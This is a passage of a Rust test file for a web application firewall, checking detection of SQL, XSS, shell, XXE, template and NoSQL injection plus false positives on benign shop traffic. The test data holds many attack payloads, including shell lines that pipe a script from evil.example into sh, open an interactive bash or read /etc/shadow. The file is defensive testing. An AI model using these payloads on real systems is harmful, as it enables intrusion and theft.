use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

use proptest::prelude::*;

use haldir_core::{
    AdaptiveRateGuard, ConfigError, HaldirConfig, MAX_RATE_TRACKED_IPS, MAX_SCRIPT_PROBE_IPS,
    ScriptProbeGuard, WafConfig, WafFindingKind, WafMode, WafRequestView, detect_protocol_anomaly,
    inspect_request, is_clean_static_asset_request, is_inline_404_probe_path, is_path_excluded,
    is_probeable_script_path, script_probe_path_hash, script_probe_slot,
};

fn enabled_waf() -> WafConfig {
    WafConfig {
        enabled: true,
        ..WafConfig::default()
    }
}

fn get_req<'a>(path: &'a str, query: Option<&'a str>, headers: &'a [(&'a str, &'a str)]) -> WafRequestView<'a> {
    WafRequestView {
        method: "GET",
        path,
        query,
        headers,
        body: None,
        is_http10: false,
    }
}

#[test]
fn waf_config_defaults_toml_backcompat_and_validation() {
    let default_cfg = HaldirConfig::default();
    assert!(!default_cfg.waf.enabled);
    assert_eq!(default_cfg.waf.mode, WafMode::Tarpit);
    assert!(default_cfg.waf.syntactic_sqli);
    assert!(default_cfg.waf.syntactic_xss);
    assert!(default_cfg.waf.syntactic_shell);
    assert!(default_cfg.waf.protocol_anomalies);
    assert_eq!(default_cfg.waf.inspect_post_body_bytes, 8192);
    assert_eq!(default_cfg.waf.rate_limit_rpm, 120);
    assert!(default_cfg.waf.exclude_paths.is_empty());
    assert!(default_cfg.waf.validate().is_ok());

    assert_eq!(WafMode::Detect.as_str(), "detect");
    assert_eq!(WafMode::Tarpit.as_str(), "tarpit");
    assert_eq!(WafMode::Block.as_str(), "block");
    assert_eq!(WafFindingKind::SyntacticSqli.as_str(), "syntactic_sqli");
    assert_eq!(WafFindingKind::SyntacticXss.as_str(), "syntactic_xss");
    assert_eq!(WafFindingKind::SyntacticShell.as_str(), "syntactic_shell");
    assert_eq!(WafFindingKind::ProtocolAnomaly.as_str(), "protocol_anomaly");
    assert_eq!(WafFindingKind::AdaptiveRateLimit.as_str(), "adaptive_rate_limit");

    // Existing TOML without [waf] stays 100% valid with opt-in disabled.
    let legacy = HaldirConfig::from_toml("mode = \"inline\"\n").expect("legacy TOML valid");
    assert!(!legacy.waf.enabled);

    // Full [waf] TOML parses and validates.
    let parsed = HaldirConfig::from_toml(
        r#"
mode = "inline"

[waf]
enabled = true
mode = "block"
syntactic_sqli = true
syntactic_xss = true
syntactic_shell = true
protocol_anomalies = true
inspect_post_body_bytes = 65536
rate_limit_rpm = 0
exclude_paths = ["/wp-admin/", "/api/webhooks"]
"#,
    )
    .expect("valid waf config");
    assert!(parsed.waf.enabled);
    assert_eq!(parsed.waf.mode, WafMode::Block);
    assert_eq!(parsed.waf.inspect_post_body_bytes, 65_536);
    assert_eq!(parsed.waf.rate_limit_rpm, 0);
    assert_eq!(parsed.waf.exclude_paths, vec!["/wp-admin/", "/api/webhooks"]);

    // Reject body cap > 65536 and blank exclude_paths.
    assert_eq!(
        HaldirConfig::from_toml("[waf]\ninspect_post_body_bytes = 65537\n"),
        Err(ConfigError::InvalidValue {
            field: "waf.inspect_post_body_bytes",
            reason: "must be <= 65536",
        })
    );
    for blank in [
        "[waf]\nexclude_paths = [\"\"]\n",
        "[waf]\nexclude_paths = [\"/ok\", \"   \"]\n",
    ] {
        assert_eq!(
            HaldirConfig::from_toml(blank),
            Err(ConfigError::InvalidValue {
                field: "waf.exclude_paths",
                reason: "must not contain blank entries",
            })
        );
    }
    assert!(HaldirConfig::from_toml("[waf]\nunknown_key = true\n").is_err());
}

#[test]
fn waf_opt_in_disabled_and_exclude_paths_with_traversal_defense() {
    let disabled = WafConfig::default();
    let attack = WafRequestView {
        method: "POST",
        path: "/search",
        query: Some("q=1'+OR+'1'='1"),
        headers: &[("User-Agent", "Mozilla/5.0 Chrome/131.0.0.0")],
        body: Some(b"<svg/onload=alert(1)>; /bin/sh -c id"),
        is_http10: true,
    };
    assert_eq!(inspect_request(&disabled, &attack), None);

    let excludes = vec!["/wp-admin/".to_owned(), "/healthz".to_owned()];
    assert!(is_path_excluded("/wp-admin/post.php", &excludes));
    assert!(is_path_excluded("/wp-admin/", &excludes));
    assert!(is_path_excluded("/wp-admin", &excludes));
    assert!(is_path_excluded("/healthz", &excludes));
    assert!(is_path_excluded("/wp-admin/post.php;v=1/a;b", &excludes));
    assert!(is_path_excluded("/wp-admin/a..b/...", &excludes));
    assert!(is_path_excluded("/wp-admin//.well-known/a%20b.c%252e", &excludes));
    // Must not match prefix-bleed siblings or traversal-bypass attempts!
    assert!(!is_path_excluded("/wp-admin-evil/post.php", &excludes));
    assert!(!is_path_excluded("/wp-admin/../search", &excludes));
    assert!(!is_path_excluded("/wp-admin/..\\search", &excludes));
    assert!(!is_path_excluded("/wp-admin/..%5csearch", &excludes));
    assert!(!is_path_excluded("/wp-admin/..%255c..%255csearch", &excludes));
    assert!(!is_path_excluded("/healthz2", &excludes));
    assert!(!is_path_excluded("/%00/wp-admin/", &excludes));

    let mut cfg = enabled_waf();
    cfg.exclude_paths = excludes;
    assert_eq!(
        inspect_request(&cfg, &get_req("/wp-admin/edit.php", Some("s=1'+OR+'1'='1"), &[])),
        None
    );
    assert_eq!(
        inspect_request(&cfg, &get_req("/wp-admin/../search", Some("s=1'+OR+'1'='1"), &[]))
            .map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );
    for backslash_bypass in [
        "/wp-admin/..\\search",
        "/wp-admin/..%5csearch",
        "/wp-admin/..%255c..%255csearch",
    ] {
        assert_eq!(
            inspect_request(&cfg, &get_req(backslash_bypass, Some("s=1'+OR+'1'='1"), &[]))
                .map(|f| f.kind),
            Some(WafFindingKind::SyntacticSqli),
            "backslash exclude_paths bypass must be inspected: {backslash_bypass}"
        );
    }
}

#[test]
fn detects_ampersand_padding_form_flood_suspicious_form_keys_and_multibyte_cookies() {
    let cfg = enabled_waf();
    let mut no_proto = enabled_waf();
    no_proto.protocol_anomalies = false;

    // 1. 65 leading `&` in query string cannot blind syntactic SQLi.
    let padded_q = format!("{}q=1'+OR+'1'='1", "&".repeat(65));
    assert_eq!(
        inspect_request(&cfg, &get_req("/search", Some(&padded_q), &[])).map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );

    // 2. 65 leading `&` in application/x-www-form-urlencoded body cannot blind syntactic SQLi.
    let padded_form = format!("{}q=1'+OR+'1'='1", "&".repeat(65));
    let padded_form_req = WafRequestView {
        method: "POST",
        path: "/login",
        query: None,
        headers: &[("Content-Type", "application/x-www-form-urlencoded")],
        body: Some(padded_form.as_bytes()),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &padded_form_req).map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );

    // 3. 65 dummy `a=1&` form params before SQLi must STILL be caught even with protocol_anomalies=false.
    let dummy_65_form = format!("{}q=1'+OR+'1'='1", "a=1&".repeat(65));
    let dummy_65_req = WafRequestView {
        method: "POST",
        path: "/login",
        query: None,
        headers: &[("Content-Type", "application/x-www-form-urlencoded")],
        body: Some(dummy_65_form.as_bytes()),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &dummy_65_req).map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );
    assert_eq!(
        inspect_request(&no_proto, &dummy_65_req).map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );

    // 3b. >256 dummy form params before SQLi still caught via tail scan when protocol_anomalies=false.
    let dummy_300_form = format!("{}q=1'+OR+'1'='1", "a=1&".repeat(300));
    let dummy_300_req = WafRequestView {
        method: "POST",
        path: "/login",
        query: None,
        headers: &[("Content-Type", "application/x-www-form-urlencoded")],
        body: Some(dummy_300_form.as_bytes()),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&no_proto, &dummy_300_req).map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );

    // 3c. A form may have as many fields as are read one by one (256). Only what goes beyond is a flood.
    let numbered = |n: usize| (0..n).map(|i| format!("f{i}={i}")).collect::<Vec<_>>().join("&");
    let submit = |body: &str| {
        let req = WafRequestView {
            method: "POST",
            path: "/submit",
            query: None,
            headers: &[("Content-Type", "application/x-www-form-urlencoded")],
            body: Some(body.as_bytes()),
            is_http10: false,
        };
        inspect_request(&cfg, &req).map(|f| (f.kind, f.fingerprint, f.location))
    };
    assert_eq!(submit(&numbered(65)), None);
    assert_eq!(submit(&numbered(256)), None);
    let flood = Some((WafFindingKind::ProtocolAnomaly, "proto:hpp_form_flood", "body"));
    assert_eq!(submit(&numbered(257)), flood);
    // Of the fields behind the last one that is read alone, the names are still read.
    assert_eq!(
        submit(&format!("{}&{}&user[$ne]=1", "a[]=1&".repeat(190).trim_end_matches('&'), numbered(66))),
        Some((WafFindingKind::SyntacticNosqli, "nosqli:bracket_operator", "body"))
    );
    // Up to there the whole form is inspected, also behind the 64th field.
    let hidden = |payload: &str| submit(&format!("{}&{payload}", numbered(200))).map(|f| f.0);
    assert_eq!(hidden("q=1'+OR+'1'='1"), Some(WafFindingKind::SyntacticSqli));
    assert_eq!(hidden("q=%3Cscript%3Ealert(1)%3C/script%3E"), Some(WafFindingKind::SyntacticXss));
    assert_eq!(hidden("user[$ne]=1"), Some(WafFindingKind::SyntacticNosqli));

    // 4. Suspicious form keys (XSS and SQLi, raw and percent-encoded).
    for (body, expected) in [
        (b"<svg/onload=alert(1)>=1".as_slice(), WafFindingKind::SyntacticXss),
        (b"1'+OR+'1'='1=x".as_slice(), WafFindingKind::SyntacticSqli),
        (b"%3Cscript%3Ealert(1)%3C/script%3E=1".as_slice(), WafFindingKind::SyntacticXss),
    ] {
        let req = WafRequestView {
            method: "POST",
            path: "/form",
            query: None,
            headers: &[("Content-Type", "application/x-www-form-urlencoded")],
            body: Some(body),
            is_http10: false,
        };
        assert_eq!(
            inspect_request(&cfg, &req).map(|f| f.kind),
            Some(expected),
            "expected {expected:?} for form key payload"
        );
    }

    // 5. >8 KiB multi-byte UTF-8 cookies slice cleanly at char boundaries without panicking or dropping payloads.
    // (a) Value boundary lands inside 2-byte UTF-8 char 'é' (odd prefix length before 2-byte chars).
    let long_sqli_cookie = format!("session=1'; DROP TABLE users--; {}", "é".repeat(5_000));
    assert_eq!(
        inspect_request(&cfg, &get_req("/account", None, &[("Cookie", &long_sqli_cookie)]))
            .map(|f| f.kind),
        Some(WafFindingKind::SyntacticSqli)
    );
    // (b) Rejoined `; ...` segment boundary lands inside 2-byte UTF-8 char 'é' (previously dropped by unwrap_or("")!).
    let long_shell_cookie = format!("sid=ab; /bin/sh -c id {}", "é".repeat(5_000));
    assert_eq!(
        inspect_request(&cfg, &get_req("/account", None, &[("Cookie", &long_shell_cookie)]))
            .map(|f| f.kind),
        Some(WafFindingKind::SyntacticShell)
    );
    // (c) Benign >8 KiB multi-byte UTF-8 cookie with 3-byte '€' produces zero FP and no panic.
    let benign_utf8_cookie = format!("pref={}; note={}", "€".repeat(3_000), "€".repeat(3_000));
    assert_eq!(
        inspect_request(&cfg, &get_req("/account", None, &[("Cookie", &benign_utf8_cookie)])),
        None
    );
}

#[test]
fn detects_obfuscated_syntactic_sqli() {
    let cfg = enabled_waf();
    let payloads = [
        "/*!50000UnIoN*/ SELECT 1,2",
        "%2F*%2150000UnIoN*%2F%20SELECT%201%2C2",
        "1/**/UNION/**/ALL/**/SELECT/**/1,2--",
        "1' OR '1'='1",
        "1%2527%2520OR%2520%25271%2527%253D%25271",
        "1' OR 'a'='a",
        "' OR 1=1",
        "1'^'1",
        "' AND 1=2--",
        "') OR ('1'='1",
        "1' AND NOT (1=2)--",
        "1 UNION (SELECT 1,2)",
        "'; WAITFOR DELAY '0:0:5'--",
        "1 AND PG_SLEEP(5)",
        "1 AND SLEEP(5)",
        "1; DROP TABLE users--",
        "1 AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))",
        "1 AND UPDATEXML(1,CONCAT(0x7e,USER()),1)",
        "1 AND BENCHMARK(5000000,MD5(1))",
        "1 UNION SELECT LOAD_FILE('/etc/passwd')",
        "1 INTO OUTFILE '/tmp/pwn'",
    ];
    for p in payloads {
        let q = format!("q={p}");
        let finding = inspect_request(&cfg, &get_req("/search", Some(&q), &[]));
        assert_eq!(
            finding.map(|f| f.kind),
            Some(WafFindingKind::SyntacticSqli),
            "expected SyntacticSqli for payload: {p:?}, got {finding:?}"
        );
    }

    // SQLi in JSON body, form body, and Cookie header.
    let json_req = WafRequestView {
        method: "POST",
        path: "/api/checkout",
        query: None,
        headers: &[("Content-Type", "application/json; charset=utf-8")],
        body: Some(br#"{"coupon":"1' OR '1'='1"}"#),
        is_http10: false,
    };
    let f = inspect_request(&cfg, &json_req).expect("JSON SQLi detected");
    assert_eq!(f.kind, WafFindingKind::SyntacticSqli);
    assert_eq!(f.location, "body");

    let cookie_req = get_req(
        "/account",
        None,
        &[("Cookie", "session=1'; DROP TABLE users--; theme=dark")],
    );
    let fc = inspect_request(&cfg, &cookie_req).expect("Cookie stacked SQLi detected");
    assert_eq!(fc.kind, WafFindingKind::SyntacticSqli);
    assert_eq!(fc.location, "header:cookie");

    // Body inspection cap strictly bounds scanned bytes.
    let mut small_cap = enabled_waf();
    small_cap.inspect_post_body_bytes = 32;
    let long_body = format!("{}1' OR '1'='1", "a".repeat(64));
    let bounded_req = WafRequestView {
        method: "POST",
        path: "/submit",
        query: None,
        headers: &[("Content-Type", "text/plain")],
        body: Some(long_body.as_bytes()),
        is_http10: false,
    };
    assert_eq!(inspect_request(&small_cap, &bounded_req), None);
}

#[test]
fn detects_syntactic_xss_and_shell_injection() {
    let cfg = enabled_waf();

    let xss_payloads = [
        "<svg/onload=alert(1)>",
        "%253Csvg%252Fonload%253Dalert%25281%2529%253E",
        "<img src=x onerror=fetch(1)>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<iframe src=\"https://evil.example\">",
        "<body onload=eval(document.cookie)>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "javascript:alert(1)",
        "java\tscript:alert(1)",
        "vbscript:msgbox(1)",
        "data:text/html;base64,PHNjcmlwdD4=",
        "';document.cookie//",
        "\";window.location='https://evil.example'",
        "';eval(atob('MQ=='))",
        "String.fromCharCode(88,83,83)",
    ];
    for p in xss_payloads {
        let q = format!("input={p}");
        let finding = inspect_request(&cfg, &get_req("/profile", Some(&q), &[]));
        assert_eq!(
            finding.map(|f| f.kind),
            Some(WafFindingKind::SyntacticXss),
            "expected SyntacticXss for payload: {p:?}, got {finding:?}"
        );
    }

    // JSON Unicode-escaped XSS.
    let json_xss = WafRequestView {
        method: "PUT",
        path: "/api/profile",
        query: None,
        headers: &[("Content-Type", "application/json")],
        body: Some(br#"{"bio":"\u003csvg/onload=alert(1)\u003e"}"#),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &json_xss).map(|f| f.kind),
        Some(WafFindingKind::SyntacticXss)
    );

    let shell_payloads = [
        "; /bin/sh -c id",
        "$(cat${IFS}/etc/passwd)",
        "`whoami`",
        "x %26%26 /bin/bash -i",
        "x | cat /etc/shadow",
        "x; curl https://evil.example/p.sh | sh",
        "x; wget http://198.51.100.1/x",
        "x; cmd.exe /c whoami",
        "x; powershell -enc ZQBjAGgAbwA=",
        "x || python3 -c 'import os'",
        "x; uname -a",
        "x; id",
    ];
    for p in shell_payloads {
        let q = format!("host={p}");
        let finding = inspect_request(&cfg, &get_req("/tools/ping", Some(&q), &[]));
        assert_eq!(
            finding.map(|f| f.kind),
            Some(WafFindingKind::SyntacticShell),
            "expected SyntacticShell for payload: {p:?}, got {finding:?}"
        );
    }

    // Raw `&&` chained shell command inside POST body and User-Agent header.
    let raw_shell_body = WafRequestView {
        method: "POST",
        path: "/tools/exec",
        query: None,
        headers: &[("Content-Type", "text/plain")],
        body: Some(b"x && /bin/bash -i"),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &raw_shell_body).map(|f| f.kind),
        Some(WafFindingKind::SyntacticShell)
    );

    // Shell injection inside form-urlencoded POST body and Cookie header.
    let form_shell = WafRequestView {
        method: "POST",
        path: "/contact",
        query: None,
        headers: &[("Content-Type", "application/x-www-form-urlencoded")],
        body: Some(b"msg=%24%28cat%24%7BIFS%7D%2Fetc%2Fpasswd%29"),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &form_shell).map(|f| f.kind),
        Some(WafFindingKind::SyntacticShell)
    );
    let cookie_shell = get_req("/home", None, &[("Cookie", "sid=abc; /bin/sh -c id")]);
    assert_eq!(
        inspect_request(&cfg, &cookie_shell).map(|f| f.kind),
        Some(WafFindingKind::SyntacticShell)
    );
}

#[test]
fn detects_protocol_anomalies_and_hpp() {
    let cfg = enabled_waf();

    // 1. Modern Chrome/131 claiming HTTP/1.0.
    let chrome_10 = WafRequestView {
        method: "GET",
        path: "/",
        query: None,
        headers: &[(
            "User-Agent",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        )],
        body: None,
        is_http10: true,
    };
    assert_eq!(
        inspect_request(&cfg, &chrome_10).map(|f| (f.kind, f.fingerprint)),
        Some((WafFindingKind::ProtocolAnomaly, "proto:modern_browser_http10"))
    );

    // 2. Modern Firefox/132 claiming HTTP/1.0.
    let ff_10 = WafRequestView {
        method: "GET",
        path: "/",
        query: None,
        headers: &[("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0")],
        body: None,
        is_http10: true,
    };
    assert_eq!(
        detect_protocol_anomaly(&ff_10).map(|f| f.kind),
        Some(WafFindingKind::ProtocolAnomaly)
    );

    // 3. Spoofed Chrome HTML nav without Accept-Language AND duplicate Host.
    let spoof_chrome = get_req(
        "/",
        None,
        &[
            ("User-Agent", "Mozilla/5.0 Chrome/131.0.0.0 Safari/537.36"),
            ("Accept", "text/html,application/xhtml+xml"),
            ("Host", "shop.example.it"),
            ("Host", "evil.example"),
        ],
    );
    assert_eq!(
        inspect_request(&cfg, &spoof_chrome).map(|f| (f.kind, f.fingerprint)),
        Some((WafFindingKind::ProtocolAnomaly, "proto:spoofed_chrome_headers"))
    );

    // 4. Severe HPP: > 64 query params.
    let flood_q = (0..65).map(|i| format!("p{i}={i}")).collect::<Vec<_>>().join("&");
    assert_eq!(
        inspect_request(&cfg, &get_req("/catalog", Some(&flood_q), &[]))
            .map(|f| (f.kind, f.fingerprint)),
        Some((WafFindingKind::ProtocolAnomaly, "proto:hpp_param_flood"))
    );

    // 5. Severe HPP: >= 5 conflicting duplicate copies of same scalar parameter.
    assert_eq!(
        inspect_request(&cfg, &get_req("/order", Some("id=1&id=2&id=3&id=4&id=5"), &[]))
            .map(|f| (f.kind, f.fingerprint)),
        Some((WafFindingKind::ProtocolAnomaly, "proto:hpp_duplicate_param"))
    );
}

#[test]
fn adaptive_rate_guard_burst_sliding_window_and_8192_cap() {
    let mut guard = AdaptiveRateGuard::new();
    let ip_v4 = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 42));
    let ip_v6_mapped: IpAddr = "::ffff:198.51.100.42".parse().expect("mapped ip");

    // limit_rpm == 0 disables rate guard completely.
    assert!(!guard.check_and_record(ip_v4, 1_000, 0));
    assert_eq!(guard.tracked_ips(), 0);

    // 5 requests allowed within window; 6th (via mapped IPv6 canonicalized to same IPv4) exceeds.
    for _ in 0..5 {
        assert!(!guard.check_and_record(ip_v4, 10_000, 5));
    }
    assert!(guard.check_and_record(ip_v6_mapped, 10_500, 5));
    assert_eq!(guard.tracked_ips(), 1);

    // After full 2-window cooldown (>= 120s), counter resets cleanly.
    assert!(!guard.check_and_record(ip_v4, 131_000, 5));

    // Bounded capacity cap at MAX_RATE_TRACKED_IPS (8192).
    let mut bounded = AdaptiveRateGuard::new();
    for idx in 0u32..9_000 {
        let a = ((idx >> 8) & 0xff) as u8;
        let b = (idx & 0xff) as u8;
        let ip = IpAddr::V4(Ipv4Addr::new(203, 0, a, b));
        let _ = bounded.check_and_record(ip, 1_000 + u64::from(idx), 100);
        assert!(bounded.tracked_ips() <= MAX_RATE_TRACKED_IPS);
    }
    assert_eq!(bounded.tracked_ips(), MAX_RATE_TRACKED_IPS);

    // IPv6 distinct clients also work cleanly.
    let v6 = IpAddr::V6(Ipv6Addr::new(0x2001, 0xdb8, 0, 0, 0, 0, 0, 1));
    assert!(!bounded.check_and_record(v6, 200_000, 10));
    assert!(bounded.tracked_ips() <= MAX_RATE_TRACKED_IPS);
}

#[test]
fn zero_false_positives_across_realistic_benign_traffic() {
    let cfg = enabled_waf();
    let benign_queries = [
        "q=L'eleganza+dell'inverno",
        "q=L'amore+%C3%A8+bello",
        "q=Borsa+Balenciaga+3+%3C+5+cm",
        "expr=3+%3C+5+and+7+%3E+2",
        "q=d'or",
        "q=Borsa+d'or+2026",
        "q=select+size+medium",
        "q=union+jack+bag",
        "sort=order+by+price",
        "note=open+cart;+select+size;+update+quantity",
        "style=Wavy+%7C+Curl",
        "city=Charlotte+%7C+NC",
        "role=Backend+%7C+Python",
        "pet=dog+%7C+cat",
        "title=TV+55%22+--+Sale",
        "dim=5'+--+height",
        "book=javascript:+the+good+parts",
        "calc=Price+$(USD)+2^3",
        "snippet=$(document).ready()",
        "email=%3Cuser@example.com%3E",
        "gift=John's+or+Jane's",
        "color[]=red&color[]=blue&color[]=green&color[]=black&color[]=white",
        "id=1&id=1&id=1&id=1&id=1",
    ];
    for q in benign_queries {
        let f = inspect_request(&cfg, &get_req("/shop/search", Some(q), &[]));
        assert_eq!(f, None, "FALSE POSITIVE on benign query: {q:?} -> {f:?}");
    }

    // Realistic Chrome/131, Safari, Firefox, Googlebot, and curl requests.
    let realistic_requests = [
        get_req(
            "/shop/borse",
            Some("q=L%27eleganza+dell%27inverno"),
            &[
                ("Host", "shop.example.it"),
                ("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
                ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
                ("Accept-Language", "it-IT,it;q=0.9,en-US;q=0.8"),
                ("Referer", "https://shop.example.it/search?q=borsa+d%27or&sort=order+by+price"),
                ("Cookie", "session=abc123; id=42; select=all; cat=shoes; token=dGVzdA=="),
            ],
        ),
        get_req(
            "/products/123",
            None,
            &[
                ("Host", "shop.example.it"),
                ("User-Agent", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"),
                ("Accept", "text/html"),
            ],
        ),
        get_req(
            "/sitemap.xml",
            None,
            &[
                ("Host", "shop.example.it"),
                ("User-Agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
                ("Accept", "*/*"),
            ],
        ),
        get_req(
            "/api/v1/health",
            None,
            &[("Host", "api.example.it"), ("User-Agent", "curl/8.7.1"), ("Accept", "application/json")],
        ),
        WafRequestView {
            method: "POST",
            path: "/api/v1/checkout",
            query: None,
            headers: &[
                ("Host", "shop.example.it"),
                ("Content-Type", "application/json"),
                ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0"),
                ("Accept-Language", "it-IT"),
            ],
            body: Some(br#"{"customer":"Lorenzo d'Amico","item":"Borsa d'or L'eleganza dell'inverno","dimensions":"3 < 5 cm","note":"Consegna 5' -- citofono 2; select gift wrap","qty":2}"#),
            is_http10: false,
        },
        WafRequestView {
            method: "POST",
            path: "/cart/update",
            query: None,
            headers: &[("Content-Type", "application/x-www-form-urlencoded")],
            body: Some(b"item=Borsa+Balenciaga+3+%3C+5+cm&gift_note=L%27amore+%C3%A8+bello&color=d%27or"),
            is_http10: false,
        },
    ];
    for (idx, req) in realistic_requests.iter().enumerate() {
        let f = inspect_request(&cfg, req);
        assert_eq!(f, None, "FALSE POSITIVE on realistic benign request #{idx}: {f:?}");
    }
}

proptest! {
    #[test]
    fn prop_inspect_request_never_panics_on_arbitrary_unicode(
        path in "\\PC{0,128}",
        query in prop::option::of("\\PC{0,256}"),
        ua in "\\PC{0,128}",
        cookie in "\\PC{0,128}",
        body in prop::collection::vec(any::<u8>(), 0..512),
        is_http10 in any::<bool>(),
    ) {
        let cfg = enabled_waf();
        let headers = [("User-Agent", ua.as_str()), ("Cookie", cookie.as_str())];
        let req = WafRequestView {
            method: "POST",
            path: &path,
            query: query.as_deref(),
            headers: &headers,
            body: Some(&body),
            is_http10,
        };
        let _ = inspect_request(&cfg, &req);
        let _ = is_path_excluded(&path, &["/wp-admin/".to_owned()]);
        let _ = is_clean_static_asset_request("GET", &path, query.as_deref());
        let _ = is_probeable_script_path(&path, Some(&cookie));
        let _ = is_inline_404_probe_path(&path);
        let _ = script_probe_path_hash(&path);
    }
}

#[test]
fn detects_xml_xxe_ssti_nosqli_and_avoids_benign_false_positives() {
    let cfg = enabled_waf();

    // 1. XML / XXE
    let xxe_body = br#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>"#;
    let xxe_req = WafRequestView {
        method: "POST",
        path: "/api/xml",
        query: None,
        headers: &[("Content-Type", "application/xml")],
        body: Some(xxe_body),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &xxe_req).map(|f| f.kind), Some(WafFindingKind::SyntacticXxe));

    let benign_xml = WafRequestView {
        method: "POST",
        path: "/api/xml",
        query: None,
        headers: &[("Content-Type", "application/xml")],
        body: Some(br#"<?xml version="1.0"?><order><id>42</id><note>Standard shipping</note></order>"#),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &benign_xml), None);

    // 2. SSTI
    for payload in [
        "name={{7*7}}",
        "q={{config.__class__.__mro__}}",
        "q=${T(java.lang.Runtime).getRuntime().exec('id')}",
        "q=#{7*7}",
    ] {
        assert_eq!(
            inspect_request(&cfg, &get_req("/render", Some(payload), &[])).map(|f| f.kind),
            Some(WafFindingKind::SyntacticSsti),
            "expected SSTI detection for {payload}"
        );
    }
    for benign in ["name={{username}}", "ref=${order_id}", "price=$10.50", "note=hello_world"] {
        assert_eq!(
            inspect_request(&cfg, &get_req("/render", Some(benign), &[])),
            None,
            "unexpected SSTI false positive on {benign}"
        );
    }

    // 3. NoSQLi (JSON keys, bracket query params, inline JSON values)
    let nosql_json = WafRequestView {
        method: "POST",
        path: "/api/login",
        query: None,
        headers: &[("Content-Type", "application/json")],
        body: Some(br#"{"username":"admin","password":{"$ne":null}}"#),
        is_http10: false,
    };
    assert_eq!(
        inspect_request(&cfg, &nosql_json).map(|f| f.kind),
        Some(WafFindingKind::SyntacticNosqli)
    );
    assert_eq!(
        inspect_request(&cfg, &get_req("/users", Some("role[$ne]=guest"), &[])).map(|f| f.kind),
        Some(WafFindingKind::SyntacticNosqli)
    );
    // Benign JSON Schema keywords must NOT false-positive.
    let benign_schema = WafRequestView {
        method: "POST",
        path: "/api/schema",
        query: None,
        headers: &[("Content-Type", "application/json")],
        body: Some(br##"{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"urn:order","$ref":"#/$defs/item"}"##),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &benign_schema), None);

    // 4. Individual toggles disable respective classes cleanly.
    let mut no_new = enabled_waf();
    no_new.syntactic_xxe = false;
    no_new.syntactic_ssti = false;
    no_new.syntactic_nosqli = false;
    assert_eq!(inspect_request(&no_new, &xxe_req), None);
    assert_eq!(inspect_request(&no_new, &get_req("/render", Some("name={{7*7}}"), &[])), None);
    assert_eq!(inspect_request(&no_new, &nosql_json), None);
}

#[test]
fn inspects_multipart_form_data_text_and_filenames_and_skips_binary_uploads() {
    let cfg = enabled_waf();
    let ct = "multipart/form-data; boundary=----HaldirBound123";

    // Text field carrying SQLi inside multipart upload must be caught.
    let sqli_mp = concat!(
        "------HaldirBound123\r\n",
        "Content-Disposition: form-data; name=\"comment\"\r\n\r\n",
        "1' OR '1'='1\r\n",
        "------HaldirBound123--\r\n"
    );
    let sqli_req = WafRequestView {
        method: "POST",
        path: "/upload",
        query: None,
        headers: &[("Content-Type", ct)],
        body: Some(sqli_mp.as_bytes()),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &sqli_req).map(|f| f.kind), Some(WafFindingKind::SyntacticSqli));

    // Malicious filename carrying XSS must be caught even on an image part.
    let xss_fn = concat!(
        "------HaldirBound123\r\n",
        "Content-Disposition: form-data; name=\"avatar\"; filename=\"<svg/onload=alert(1)>.png\"\r\n",
        "Content-Type: image/png\r\n\r\n",
        "\x00PNGDATA\r\n",
        "------HaldirBound123--\r\n"
    );
    let fn_req = WafRequestView {
        method: "POST",
        path: "/upload",
        query: None,
        headers: &[("Content-Type", ct)],
        body: Some(xss_fn.as_bytes()),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &fn_req).map(|f| f.kind), Some(WafFindingKind::SyntacticXss));

    // Binary image part body containing random/attack-like bytes must be skipped (0% FP).
    let mut benign_png = Vec::new();
    benign_png.extend_from_slice(b"------HaldirBound123\r\n");
    benign_png.extend_from_slice(b"Content-Disposition: form-data; name=\"title\"\r\n\r\n");
    benign_png.extend_from_slice(b"Summer vacation photo\r\n");
    benign_png.extend_from_slice(b"------HaldirBound123\r\n");
    benign_png.extend_from_slice(
        b"Content-Disposition: form-data; name=\"file\"; filename=\"vacation.png\"\r\nContent-Type: image/png\r\n\r\n",
    );
    benign_png.extend_from_slice(b"\x89PNG\r\n\x1a\n{{7*7}}<!ENTITY xxe SYSTEM \"file:///etc/passwd\">\r\n");
    benign_png.extend_from_slice(b"------HaldirBound123--\r\n");
    let png_req = WafRequestView {
